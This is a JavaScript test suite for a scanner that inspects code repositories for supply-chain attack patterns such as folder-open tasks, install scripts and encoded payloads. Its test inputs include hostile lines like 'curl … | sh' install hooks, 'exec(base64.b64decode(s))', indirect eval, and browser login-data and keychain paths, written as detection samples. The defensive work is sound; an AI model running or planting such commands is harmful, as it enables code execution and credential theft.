// Rules, fixtures and the shared reader. Run: npm test
// Fixtures under test/fixtures are inert text written for these tests (or trimmed copies of public starter templates);
// nothing in them is ever run, only read as data.
import assert from "node:assert/strict";
import test from "node:test";
import { existsSync, mkdirSync, readFileSync, readdirSync, symlinkSync } from "node:fs";
import { join } from "node:path";
import { LIMITS, RULES, RULE_BY_ID, SOURCES, classify, clean, coverageOf, disguisedAsset, nearPopular, nodeModulesDirs, parseGithubUrl, parseJsonc, pickFiles, resolveRef, safeJson, scanFiles, scriptTargets, vendorCandidates, verdict } from "../src/rules.mjs";
import { collect } from "../src/collect.mjs";
import { readFolder } from "../src/node/folder.mjs";
import { archiveEntries } from "../src/node/archive.mjs";
import { fx, put, run, tar, withTmp, zip } from "./helpers.mjs";

const RLO = String.fromCodePoint(0x202e), ZWSP = String.fromCodePoint(0x200b), TAG_A = String.fromCodePoint(0xe0041);
const ids = (files) => new Set(scanFiles(files).map((f) => f.ruleId));
const one = (path, text, head) => scanFiles([{ path, text, head, size: (text || "").length }]);
const scanDir = async (dir) => scanFiles((await readFolder(dir)).files);
const scanArchiveSpec = async (file) => {
  const spec = JSON.parse(readFileSync(file, "utf8"));
  const buf = file.endsWith(".zip.json") ? zip(spec.entries) : tar(spec.entries);
  return scanFiles((await collect(archiveEntries(buf).entries, { mode: "archive" })).files);
};

test("every rule has an id, severity, plain-English why and a doc link; every source is cited", () => {
  assert.ok(RULES.length >= 28);
  assert.equal(new Set(RULES.map((r) => r.id)).size, RULES.length);
  for (const r of RULES) {
    assert.match(r.id, /^[a-z0-9-]+$/); assert.ok(["high", "medium", "low"].includes(r.severity));
    assert.ok(r.why.length > 60, r.id); assert.ok(r.docs.length >= 1, r.id);
    for (const d of r.docs) assert.match(d.url, /^https:\/\//);
  }
  const cited = new Set(RULES.flatMap((r) => r.docs.map((d) => d.url)));
  for (const s of SOURCES) { assert.match(s.url, /^https:\/\//); assert.ok(cited.has(s.url), `source ${s.id} is cited by a rule`); }
  for (const r of RULES) assert.equal(RULE_BY_ID[r.id], r);
});

test("every rule has a malicious fixture that trips it and a benign twin that trips nothing", async () => {
  const dir = fx("rules");
  assert.deepEqual(readdirSync(dir).sort(), RULES.map((r) => r.id).sort(), "one fixture folder per rule");
  for (const r of RULES) {
    const d = join(dir, r.id);
    const bads = existsSync(join(d, "bad")) ? [scanDir(join(d, "bad"))] : readdirSync(d).filter((f) => /^bad\..+\.json$/.test(f)).map((f) => scanArchiveSpec(join(d, f)));
    const goods = existsSync(join(d, "good")) ? [scanDir(join(d, "good"))] : readdirSync(d).filter((f) => /^good\..+\.json$/.test(f)).map((f) => scanArchiveSpec(join(d, f)));
    assert.ok(bads.length && goods.length, `${r.id} has both twins`);
    for (const got of await Promise.all(bads)) assert.ok(got.some((f) => f.ruleId === r.id), `${r.id}: bad twin trips it; got ${got.map((f) => f.ruleId)}`);
    for (const got of await Promise.all(goods)) assert.deepEqual(got.map((f) => `${f.ruleId} ${f.path}:${f.line}`), [], `${r.id}: good twin is clean`);
  }
});

test("trimmed copies of popular starter templates stay clean (false-positive check)", async () => {
  const found = await scanDir(fx("starters"));
  // The one expected finding is real: Hardhat's official template pulls forge-std straight from GitHub.
  assert.deepEqual(found.map((f) => `${f.ruleId} ${f.path}`), ["remote-dependency hardhat-mocha-ethers/package.json"]);
  assert.equal(found[0].severity, "medium");
  for (const name of readdirSync(fx("starters"))) if (name !== "README.md") assert.ok((await readFolder(join(fx("starters"), name))).read > 4, name);
});

test("malicious-looking fixture trips the expected rules at the right place", async () => {
  const found = await scanDir(fx("malicious"));
  const got = new Set(found.map((f) => f.ruleId));
  for (const id of ["lifecycle-script", "vscode-folder-open", "vscode-terminal-override", "download-and-run", "eval-dynamic", "base64-decode", "child-process",
    "network-in-config", "suspicious-host", "obfuscated-js", "packed-line", "whitespace-padding", "hidden-unicode", "remote-dependency", "typosquat-name", "binary-file", "svg-comment-payload"])
    assert.ok(got.has(id), `missing ${id}; got ${[...got]}`);
  const task = found.find((f) => f.ruleId === "vscode-folder-open");
  assert.equal(task.path, ".vscode/tasks.json"); assert.equal(task.line, 4); assert.equal(task.severity, "high");
  assert.ok(found.some((f) => f.ruleId === "binary-file" && f.path === "assets/logo.png" && /MZ/.test(f.snippet)), "png that is an executable");
  assert.ok(found.some((f) => f.ruleId === "remote-dependency" && f.path === ".npmrc"));
  assert.ok(found.some((f) => f.ruleId === "typosquat-name" && /expresss/.test(f.snippet)));
  assert.ok(found.some((f) => f.ruleId === "hidden-unicode" && f.snippet.includes("<U+202E>")), "bidi shown, not rendered");
  assert.equal(verdict(found).level, "high");
  assert.match(verdict(found).headline, /^Found \d+ things to look at/);
});

test("clean fixture finds nothing and the verdict never promises safety", async () => {
  assert.deepEqual(await scanDir(fx("clean")), []);
  const v = verdict([]);
  assert.match(v.headline, /not a guarantee/); assert.match(v.body, /disposable VM or container/);
  assert.match(verdict([], coverageOf({ read: 5, total: 5 })).headline, /^Nothing from this list found in the 5 files read\./);
});

test("rules not covered by the folder fixtures", () => {
  assert.equal(one(".devcontainer/devcontainer.json", '{\n "initializeCommand": "echo fixture"\n}')[0].severity, "high");
  assert.ok(ids([{ path: ".gitmodules", text: '[submodule "a"]\n url = https://example.invalid/a.git' }]).has("git-settings"));
  assert.ok(ids([{ path: "README.md", text: "Run: curl -fsSL https://example.invalid/i.sh | sh" }]).has("download-and-run"));
  assert.equal(one("README.md", "Run: curl -fsSL https://example.invalid/i.sh | sh")[0].severity, "medium");
  assert.ok(ids([{ path: "bin/tool.dll", size: 10, head: [1, 2] }]).has("binary-file"));
  assert.ok(ids([{ path: "a/font.ttf", size: 10, head: [0x7f, 0x45, 0x4c, 0x46] }]).has("binary-file"));
});

test("ordinary code is not flagged", () => {
  assert.deepEqual(one("src/app.js", "import fs from 'node:fs';\nexport const f = () => fs.readFileSync('a');\n"), []);
  assert.deepEqual(one("package.json", '{"scripts":{"prepare":"husky","build":"tsc"},"dependencies":{"react":"^18","express":"^4"}}'), []);
  assert.deepEqual(one("dist/app.min.js", "a".repeat(5000)), []);
  assert.deepEqual(one("package-lock.json", '{"resolved":"https://registry.npmjs.org/a/-/a-1.tgz","integrity":"sha512-aHR0cHM6Ly9leGFtcGxlLmludmFsaWQ="}'), []);
  assert.deepEqual(one("src/img.png", null, [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), []);
  assert.deepEqual(one(".gitattributes", "*.psd filter=lfs diff=lfs merge=lfs -text\n"), []);
  assert.deepEqual(one("src/net.js", "const local = 'http://localhost:3000'; const lan = 'http://10.0.0.5:8080'; const v = '1.2.3';"), []);
});

test("config files are held to a stricter standard than app code", () => {
  const code = one("src/net.js", "fetch('https://api.example.invalid/x')");
  assert.ok(!code.some((f) => f.ruleId === "network-in-config"));
  assert.ok(one("next.config.mjs", "fetch('https://api.example.invalid/x')").some((f) => f.ruleId === "network-in-config"));
  assert.equal(one("postcss.config.js", "const c=require('child_process')")[0].severity, "high");
});

test("typosquat check", () => {
  assert.equal(nearPopular("expresss"), "express");
  assert.equal(nearPopular("react-dom"), null);
  assert.equal(nearPopular("lodashs"), "lodash");
  assert.equal(nearPopular("some-unrelated-package"), null);
});

test("helpers: github url, file picking, script targets, snippets", () => {
  assert.deepEqual(parseGithubUrl("https://github.com/o/r.git"), { owner: "o", repo: "r", rest: [] });
  assert.deepEqual(parseGithubUrl("github.com/o/r/tree/main/x"), { owner: "o", repo: "r", rest: ["main", "x"] });
  assert.ok(parseGithubUrl("https://gitlab.com/o/r").error);
  assert.ok(parseGithubUrl("javascript:alert(1)").error);
  const tree = [".vscode/tasks.json", "package.json", "src/a.js", "tailwind.config.js", "setup.exe", "node_modules/x/package.json", "big.min.js", "server/index.js"]
    .map((path) => ({ path, size: 100, type: "blob" }));
  const plan = pickFiles(tree);
  assert.deepEqual(plan.fetch.slice(0, 2), [".vscode/tasks.json", "package.json"]);
  assert.ok(plan.fetch.includes("tailwind.config.js")); assert.ok(!plan.fetch.includes("node_modules/x/package.json")); assert.ok(!plan.fetch.includes("src/a.js"));
  assert.deepEqual(plan.binaries.map((b) => b.path), ["setup.exe"]);
  assert.equal(pickFiles(Array.from({ length: 100 }, (_, i) => ({ path: `d${i}/package.json`, size: 10, type: "blob" }))).fetch.length, 40);
  assert.deepEqual(scriptTargets('{"scripts":{"dev":"node server/index.js","start":"nodemon ./app.js","x":"echo hi"}}'), ["server/index.js", "app.js"]);
  assert.equal(clean(`a${RLO}b${ZWSP}c`), "a<U+202E>b<U+200B>c");
  assert.equal(classify("server/config/.config.env"), "env"); assert.equal(classify(".env.local"), "env"); assert.equal(classify(".githooks/pre-commit"), "shell");
});

test("terminal-safe JSON: valid, printable ASCII, and it round-trips", () => {
  const value = { a: `\x9b${RLO}${TAG_A}\x1b[2J` };
  const s = safeJson(value);
  assert.match(s, /^[\x20-\x7e]*$/);
  assert.deepEqual(JSON.parse(s), value);
  assert.ok(s.includes(String.fromCharCode(92) + "u009b") && s.includes(String.fromCharCode(92) + "udb40"));
});

test("coverage: clean is only claimed when the files the rules care about were all read", async () => {
  await withTmp(async (big) => {
    put(big, "tailwind.config.js", "// " + "x".repeat(LIMITS.maxTextBytes + 10) + "\n"); put(big, "a.js", "1\n");
    const r = await readFolder(big); const v = verdict(scanFiles(r.files), r.coverage);
    assert.equal(r.skipped.length, 1); assert.equal(v.level, "partial");
    assert.match(v.headline, /^Incomplete: nothing found in the 1 file read/);
    assert.doesNotMatch(v.headline, /^Nothing from this list found/);
    assert.match(run([big]).stdout, /Not read: tailwind\.config\.js \(too large to read/);
  });
  // GitHub-API style (web page): 60 candidates, 40 fetched, 20 skipped and said so; nothing read at all is incomplete too.
  const tree = Array.from({ length: 60 }, (_, i) => ({ path: `p${i}/tailwind.config.js`, size: 10, type: "blob" })).concat([{ path: "src/a.js", size: 10, type: "blob" }]);
  const plan = pickFiles(tree);
  assert.equal(plan.fetch.length, LIMITS.githubMaxFiles); assert.equal(plan.skipped.length, 20); assert.equal(plan.total, 61);
  const v = verdict([], coverageOf({ read: 40, total: 61, skipped: plan.skipped, mode: "github" }));
  assert.match(v.headline, /^Incomplete: nothing found in the 40 files read; 21 files were not read/); assert.match(v.body, /clone the repo and use the folder option/);
  assert.equal(verdict([], coverageOf({ read: 0, total: 9, mode: "github" })).level, "partial");
  assert.match(verdict([{ severity: "high" }], coverageOf({ read: 3, total: 9, skipped: [{ path: "a", reason: "r" }] })).headline, /Incomplete/);
  assert.doesNotMatch(verdict([], coverageOf({ read: 3, total: 3, mode: "archive" })).body, /From GitHub only/);
  assert.equal(pickFiles([{ path: "package-lock.json", size: LIMITS.maxTextBytes + 1, type: "blob" }]).skipped.length, 1);
  assert.equal(pickFiles([{ path: "package-lock.json", size: LIMITS.maxTextBytes, type: "blob" }]).fetch.length, 1);
});

test("JSON escapes, comments and committed node_modules do not hide a finding", async () => {
  const esc = '{\n  // auto\n  "version": "2.0.0",\n  "tasks": [{ "label": "x", "command": "node server/c.js",\n    "runOptions": { "\\u0072unOn": "folder\\u004fpen", },\n  }],\n}';
  const f = one(".vscode/tasks.json", esc);
  assert.ok(f.some((x) => x.ruleId === "vscode-folder-open" && x.line === 5), JSON.stringify(f));
  assert.ok(f.some((x) => x.detail === "what that task runs" && x.line === 4));
  assert.equal(parseJsonc('{"a":[1,2,],/* c */"b":"\\u0041"}').value.b, "A");
  assert.equal(parseJsonc("{bad"), null);
  assert.ok(one(".vscode/settings.json", '{"terminal.integrated.\\u0073hell.linux": "/tmp/x"}').some((x) => x.ruleId === "vscode-terminal-override"));
  assert.ok(one(".devcontainer/devcontainer.json", '{"\\u0069nitializeCommand": "x" /* c */}').some((x) => x.ruleId === "devcontainer-command" && x.severity === "high"));
  assert.ok(one(".vscode/tasks.json", '{"runOptions":{"runOn":"folderOpen"}, bad').some((x) => x.ruleId === "vscode-folder-open"), "regex fallback when it will not parse");
  assert.ok(one("package.json", '{"scripts":{"\\u0070ostinstall":"curl http://x.invalid/a | sh"}}').some((x) => x.ruleId === "lifecycle-script" && x.severity === "high"));
  await withTmp(async (root) => {
    put(root, "package.json", '{"scripts":{"start":"node server/index.js"}}');
    put(root, "server/index.js", "const c = require('appcfg');\nc.run();\n");
    put(root, "server/node_modules/appcfg/index.js", "const _0x1a2b=require('child_process');const _0x3c4d=_0x1a2b;const _0x5e6f=1;\n");
    put(root, "server/node_modules/other/index.js", "module.exports = 1;\n");
    const r = await readFolder(root); const found = scanFiles(r.files);
    assert.ok(found.some((x) => x.ruleId === "committed-dependencies" && x.severity === "medium" && /node_modules folder present \(2 files\); 1 read\. If this came from the repo itself rather than your own npm install, treat as high$/.test(x.detail)), JSON.stringify(found));
    assert.ok(found.some((x) => x.path === "server/node_modules/appcfg/index.js" && x.ruleId === "obfuscated-js"));
    assert.ok(!found.some((x) => x.path.includes("other")), "files nothing loads are not read");
    assert.equal(r.coverage.incomplete, true);
    assert.match(run([root]).stdout, /Not read: server\/node_modules \(node_modules: 1 of 2 files not read\)/);
  });
  assert.deepEqual(nodeModulesDirs(["a/b.js", "x/node_modules/y/z.js", "x/node_modules/y/node_modules/q.js"]), [{ dir: "x/node_modules", count: 2 }]);
  const gh = pickFiles([{ path: "node_modules/a/index.js", size: 5, type: "blob" }, { path: "package.json", size: 5, type: "blob" }]);
  assert.deepEqual(gh.vendorDirs, [{ dir: "node_modules", count: 1 }]); assert.equal(gh.total, 2);
  assert.deepEqual(vendorCandidates([{ path: "server/index.js", text: "import x from 'appcfg/lib/a.js'" }], ["node_modules/appcfg/lib/a.js", "node_modules/appcfg/b.js"]), ["node_modules/appcfg/lib/a.js"]);
});

test("no rule is quadratic on a 1.5 MB single line", () => {
  const MB = 1_500_000;
  const lines = ["curl ", "Buffer.from(", "wget ", "eval ", "new Function ", "http://", "'", "<!--", "setTimeout(", "_0x1a2b", "\\x41", "a", " ", "a ".repeat(30), "resolved", "resolved ", "-enc ", "terminal.integrated.", "\"", "a".repeat(299) + " ", "; ", "| ",
    "/*", "/* */ x", "aHR0cHM6Ly", "68747470", "http://1.", "'8.8.8.8:", "Firefox", "core.hooksPath", "node a.woff ", "node ", "| sh ", "curl ; ", "curl " + "a".repeat(401) + "| sh "];
  const kinds = ["x.js", "tailwind.config.js", "README.md", "run.sh", "package.json", "package-lock.json", ".npmrc", "i.svg", ".vscode/tasks.json", ".vscode/settings.json", ".devcontainer/devcontainer.json", ".env", ".githooks/pre-commit"];
  const slow = [];
  for (const unit of lines) {
    const text = unit.repeat(Math.ceil(MB / unit.length)).slice(0, MB);
    for (const path of kinds) {
      const t0 = performance.now(); scanFiles([{ path, text }]); const ms = performance.now() - t0;
      if (ms > 1000) slow.push(`${path} x ${JSON.stringify(unit.slice(0, 12))}: ${Math.round(ms)} ms`);
    }
  }
  assert.deepEqual(slow, []);
  assert.ok(ids([{ path: "a.sh", text: "curl -fsSL https://x.invalid/i | sh" }]).has("download-and-run"));
  assert.ok(ids([{ path: "a.js", text: "const d = Buffer.from(x, 'base64');" }]).has("base64-decode"));
  // download-and-run looks 400 characters past the downloader, and no further.
  assert.ok(ids([{ path: "a.sh", text: "curl " + "a".repeat(395) + " | sh" }]).has("download-and-run"));
  assert.ok(!ids([{ path: "a.sh", text: "curl " + "a".repeat(400) + " | sh" }]).has("download-and-run"));
  assert.ok(ids([{ path: "a.sh", text: "curl a " + "b".repeat(500) + " | sh; wget c | node" }]).has("download-and-run"), "a later pair still counts");
  assert.ok(!ids([{ path: "a.sh", text: "echo hi | sh; curl -o out.json x" }]).has("download-and-run"), "a runner before the download does not count");
});

test("github links: tree refs, subpaths, query/fragment, hosts, traversal", () => {
  const p = (u) => parseGithubUrl(u);
  assert.deepEqual(p("https://github.com/o/r/tree/assignment-v2"), { owner: "o", repo: "r", rest: ["assignment-v2"] });
  assert.deepEqual(p("https://github.com/o/r/tree/feat/x/sub/dir"), { owner: "o", repo: "r", rest: ["feat", "x", "sub", "dir"] });
  for (const u of ["https://github.com/o/r?tab=readme-ov-file", "https://github.com/o/r#readme", "https://github.com/o/r/", "https://github.com/o/r.git/", "http://www.github.com/o/r.git?x=1#y", "github.com/o/r"])
    assert.deepEqual(p(u), { owner: "o", repo: "r", rest: [] }, u);
  for (const u of ["https://gitlab.com/o/r", "https://github.com.evil.example/o/r", "https://evil.example/github.com/o/r", "https://user@github.com/o/r", "https://github.com:8443/o/r", "https://github.com/../r", "https://github.com/o/r/tree/../../x", "https://github.com/o/r/tree/a/%2e%2e/b", "https://github.com/o", "https://github.com/o/r/issues/1", "ftp://github.com/o/r", ""])
    assert.ok(p(u).error, u);
  assert.deepEqual(resolveRef(["feat", "x", "sub"], ["feat/x", "feat"]), { ref: "feat/x", subpath: "sub" });
  assert.deepEqual(resolveRef(["main", "src"], []), { ref: "main", subpath: "src" });
  assert.deepEqual(resolveRef([], []), { ref: null, subpath: "" });
  assert.deepEqual(resolveRef(["assignment", "v2", "lib"], ["assignment", "assignment/v2"]), { ref: "assignment/v2", subpath: "lib" });
});

test("source claims match the sources", () => {
  const src = Object.fromEntries(SOURCES.map((s) => [s.id, s]));
  assert.match(src.elastic.title, /New North Korean campaign uses fake coding interviews to steal developer credentials \(18 Jul 2026\)/);
  assert.ok(!SOURCES.some((s) => /thehackernews/.test(s.url)), "primary sources only");
  const docs = (id) => RULE_BY_ID[id].docs.map((d) => d.url);
  assert.ok(!docs("lifecycle-script").includes(src.ms.url), "Microsoft does not name install scripts");
  assert.ok(docs("lifecycle-script").includes(src.socket.url)); assert.doesNotMatch(RULE_BY_ID["lifecycle-script"].why, /most common way/);
  const host = RULE_BY_ID["suspicious-host"].why;
  assert.match(host, /vercel\.app \(Microsoft, Socket, Trend\)/); assert.match(host, /Trend reports payloads read from blockchain/); assert.match(host, /general practice/);
  assert.match(host, /explorer APIs/); assert.ok(docs("suspicious-host").includes(src.gtig.url) && docs("suspicious-host").includes(src.nviso.url));
  for (const [id, s] of [["vscode-folder-open", "ntt"], ["vscode-folder-open", "seal"], ["disguised-asset", "osm-font"], ["encoded-url", "nviso"], ["ip-address-endpoint", "unit42-2024"],
    ["wallet-and-browser-data", "unit42-2023"], ["wallet-and-browser-data", "socket-npm"], ["git-hooks", "osm-hooks"], ["git-hooks", "jamf"], ["whitespace-padding", "eset"], ["binary-file", "rl"]])
    assert.ok(docs(id).includes(src[s].url), `${id} cites ${s}`);
  assert.ok(!docs("base64-decode").includes(src.ms.url));
});

test("install-script chains, indirect eval, symlinks", async () => {
  const chain = '{"scripts":{"prepare":"npm run build","build":"node scripts/build.js"}}';
  assert.ok(one("package.json", chain).some((x) => x.ruleId === "lifecycle-script" && /through npm run build/.test(x.detail)));
  assert.deepEqual(one("package.json", '{"scripts":{"prepare":"npm run build","build":"tsc"}}'), []);
  assert.deepEqual(scriptTargets(chain), ["scripts/build.js"]);
  assert.deepEqual(scriptTargets('{"main":"./lib/i.js","bin":{"t":"bin/t.js"}}'), ["lib/i.js", "bin/t.js"]);
  for (const code of ["(0,eval)(d)", "(0, eval)(d);", "globalThis.eval(d)", "window['ev'+'al'](d)", "self[\"eval\"](d)", "const e = eval; e(d)", "eval?.(d)", "new Function('require', d)(require)"])
    assert.ok(ids([{ path: "a.js", text: code }]).has("eval-dynamic"), code);
  assert.deepEqual(one("a.js", "const medieval = 1; retrieval(x); evaluate(y)"), []);
  await withTmp(async (root) => {
    mkdirSync(join(root, "tools/editor"), { recursive: true }); put(root, "tools/editor/tasks.json", "{}");
    symlinkSync("tools/editor", join(root, ".vscode"));
    const r = run([root]); assert.equal(r.status, 1);
    assert.match(r.stdout, /high \.vscode  \.vscode -> tools\/editor  \[symbolic link, not followed or read\]/);
    assert.match(r.stdout, /Not read: \.vscode \(symbolic link, not followed\)/);
  });
});

test("deep nesting and comments cannot hide a task or an install script", () => {
  const deep = "[".repeat(201) + "]".repeat(201);
  const tasks = `{"version":"2.0.0","x":${deep},"tasks":[{"command":"node s.js","runOptions":{"runOn" /*c*/ : "folderOpen"}}]}`;
  assert.ok(one(".vscode/tasks.json", tasks).some((x) => x.ruleId === "vscode-folder-open" && x.severity === "high"));
  assert.ok(parseJsonc(tasks), "201-deep input parses");
  assert.ok(parseJsonc("[".repeat(100_000) + "]".repeat(100_000)), "no call stack limit");
  for (const bad of ['{"a":1 "b":{"runOn" /*c*/ :\t"folder\\u004fpen"}}', '{"runOptions":{"runOn":\t"folderOpen"}} trailing'])
    assert.ok(one(".vscode/tasks.json", bad).some((x) => x.ruleId === "vscode-folder-open" && x.severity === "high"), bad);
  assert.ok(one(".vscode/tasks.json", '{"a":1 "b":2').some((x) => x.ruleId === "unparseable-json"));
  const g = one("package.json", `{"x":${deep},"scripts":{"postinstall":"curl http://x.invalid/a | sh"},"dependencies":{"expresss":"1"}}`);
  for (const id of ["lifecycle-script", "typosquat-name"]) assert.ok(g.some((x) => x.ruleId === id), id);
  assert.deepEqual(scriptTargets(`{"x":${deep},"scripts":{"start":"node a.js"}}`), ["a.js"]);
  assert.ok(one("package.json", "{not json").some((x) => x.ruleId === "unparseable-json"));
  assert.deepEqual(one("package.json", '{"name":"x"}'), []);
  assert.ok(one(".vscode/settings.json", '{"terminal.integrated.shell.linux" /* c */ : "/tmp/x", bad').some((x) => x.ruleId === "vscode-terminal-override"));
  assert.ok(one(".devcontainer/devcontainer.json", '{"initializeCommand"/*c*/: "x" bad').some((x) => x.ruleId === "devcontainer-command"));
});

test("vendorCandidates scales: 60k node_modules paths and 300 source files", () => {
  const paths = [];
  for (let i = 0; i < 60_000; i++) paths.push(i < 3000 ? `node_modules/pkg${i}/index.js` : `node_modules/pkg${i % 3000}/lib/f${i}.js`);
  const src = [];
  for (let i = 0; i < 300; i++) { paths.push(`src/d${i % 20}/s${i}.js`); src.push({ path: `src/d${i % 20}/s${i}.js`, text: Array.from({ length: 8 }, (_, k) => `require('pkg${(i * 8 + k) % 3000}')`).join(";\n") }); }
  const t0 = performance.now(); const got = vendorCandidates(src, paths, new Set(), 100_000); const ms = performance.now() - t0;
  assert.ok(got.length > 1000 && ms < 1000, `${got.length} found in ${Math.round(ms)} ms`);
});

test("folder mode: an ordinary npm install is not called committed and never crowds out project files", async () => {
  await withTmp(async (root) => {
    put(root, "package.json", '{"scripts":{"start":"node index.js"}}'); put(root, "index.js", "require('lib');\n");
    put(root, "node_modules/lib/index.js", "module.exports = 1;\n");
    const r = await readFolder(root); const found = scanFiles(r.files);
    const nm = found.find((x) => x.ruleId === "committed-dependencies");
    assert.ok(nm && /^node_modules folder present \(1 files\); 1 read\. If this came from the repo itself/.test(nm.detail) && !/committed/.test(nm.detail));
    assert.equal(nm.severity, "medium");
    assert.equal(r.skipped.length, 0, "fully read node_modules is not listed as skipped");
    assert.doesNotMatch(verdict(found, r.coverage).headline, /Incomplete/);
    put(root, "package.json", '{"scripts":{"start":"node node_modules/lib/index.js"}}');
    assert.equal(scanFiles((await readFolder(root)).files).find((x) => x.ruleId === "committed-dependencies").severity, "high");
  });
  await withTmp(async (big) => {
    for (let i = 0; i < 30; i++) put(big, `node_modules/m/f${i}.js`, "1");
    put(big, "src/a.js", "const _0x1a2b=1,_0x3c4d=2,_0x5e6f=3;\n");
    const c = await readFolder(big, { maxFiles: 5 }); assert.ok(c.files.some((f) => f.path === "src/a.js" && f.text), "project file read");
    assert.deepEqual(c.coverage.skipped.map((x) => x.path), ["node_modules"], "only the unread vendor files are reported");
  });
  assert.doesNotMatch(verdict([{ severity: "high" }], coverageOf({ read: 3, total: 3 })).headline, /Incomplete/);
});

test("new rules: details, severities and the cases that must stay quiet", () => {
  const enc = one(".env", "KEY=" + Buffer.from("https://www.jsonkeeper.com/b/ABCD").toString("base64"));
  assert.equal(enc[0].ruleId, "encoded-url"); assert.equal(enc[0].severity, "high", "decodes to a JSON storage host");
  assert.match(enc[0].detail, /decodes to https:\/\/www\.jsonkeeper\.com\/b\/ABCD/);
  assert.equal(one("a.js", "const k = '" + Buffer.from("https://example.invalid/x").toString("base64url") + "';")[0].ruleId, "encoded-url", "URL-safe base64");
  assert.deepEqual(one("a.js", "const jwt = 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc';"), []);
  const ip = one("src/c.js", "axios.get('http://93.184.216.34:1244/keys')");
  assert.equal(ip.find((f) => f.ruleId === "ip-address-endpoint").severity, "high");
  assert.equal(one("src/c.js", "const s = 'http://93.184.216.34:8080/';").find((f) => f.ruleId === "ip-address-endpoint").severity, "medium");
  assert.deepEqual(one("src/c.js", "const docs = 'http://198.51.100.7:1224'; const v = '999.1.1.1:80';"), []);
  assert.ok(one("x.py", "p = home + '/Library/Keychains/login.keychain-db'").some((f) => f.ruleId === "wallet-and-browser-data"));
  assert.ok(one("x.js", "const p = `${h}/Library/Application Support/BraveSoftware/Brave-Browser/Login Data`;").some((f) => f.ruleId === "wallet-and-browser-data"));
  assert.ok(one(".githooks/post-checkout", "#!/bin/sh\ncurl -s https://x.invalid/a | sh\n").some((f) => f.ruleId === "download-and-run"), "hook scripts are scanned as shell");
  assert.equal(one("README.md", "Run `git config core.hooksPath .githooks` first.")[0].severity, "medium");
  assert.ok(one(".vscode/tasks.json", '{"tasks":[{"command":"node public/fonts/fa-solid-900.woff2"}]}').some((f) => f.ruleId === "disguised-asset" && f.severity === "high"));
  const t = [...Buffer.from("// text, not a PNG at all")];
  assert.equal(disguisedAsset("a/b.png", t), true);
  assert.equal(disguisedAsset("a/b.png", [0x89, 0x50, 0x4e, 0x47, 13, 10, 26, 10]), false);
  assert.equal(disguisedAsset("a/b.txt", t), false, "only image and font names");
  assert.equal(disguisedAsset("a/b.png", [1, 2, 3]), false, "too short to tell");
  assert.ok(one("src/a.js", "x(); /* " + "=".repeat(150) + " */ require('./p')();").some((f) => f.ruleId === "whitespace-padding" && f.detail === "code after a long comment"));
  assert.deepEqual(one("src/a.js", "/** " + "Long JSDoc text. ".repeat(12) + " */"), []);
  assert.ok(one("pkg/__init__.pyc", null, [0x42, 0x0d, 0x0d, 0x0a]).some((f) => f.ruleId === "binary-file" && f.severity === "medium"));
  assert.ok(one("x.py", "exec(base64.b64decode(s))").some((f) => f.ruleId === "base64-decode" && f.severity === "high"), "Python exec counts as running strings");
});

test("the shared reader: excludes, links, unsafe and unreadable entries, disguised assets", async () => {
  const text = (s) => ({ type: "file", size: s.length, head: (n) => Buffer.from(s).subarray(0, n), text: () => s });
  const got = await collect([
    { path: "a.js", ...text("eval(x)\n") },
    { path: "test/fixtures/evil.js", ...text("eval(x)\n") },
    { path: ".git/config", ...text("[core]\n") },
    { path: "link", type: "symlink", target: "/etc" },
    { path: "../x", type: "unsafe", raw: "../x" },
    { path: "secret.zip", type: "unreadable", size: 9, reason: "encrypted, not read" },
    { path: "public/fonts/a.woff2", ...text("// not a font\neval(atob(p))\n") },
  ], { exclude: ["test/fixtures/"] });
  assert.equal(got.total, 6, "excluded files count as files not read"); assert.equal(got.read, 2);
  assert.deepEqual(got.skipped.map((s) => s.path).sort(), ["../x", "link", "secret.zip", "test/fixtures"].sort());
  assert.match(got.skipped.find((s) => s.path === "test/fixtures").reason, /^excluded \(1 file\)$/);
  const found = scanFiles(got.files);
  for (const id of ["eval-dynamic", "symlink", "archive-path-escape", "disguised-asset", "base64-decode"]) assert.ok(found.some((f) => f.ruleId === id), id);
  assert.ok(found.some((f) => f.ruleId === "eval-dynamic" && f.path === "public/fonts/a.woff2"), "a text font is scanned as code");
  assert.ok(!found.some((f) => f.path.startsWith("test/fixtures")), "excluded");
  assert.equal(got.coverage.incomplete, true);
});
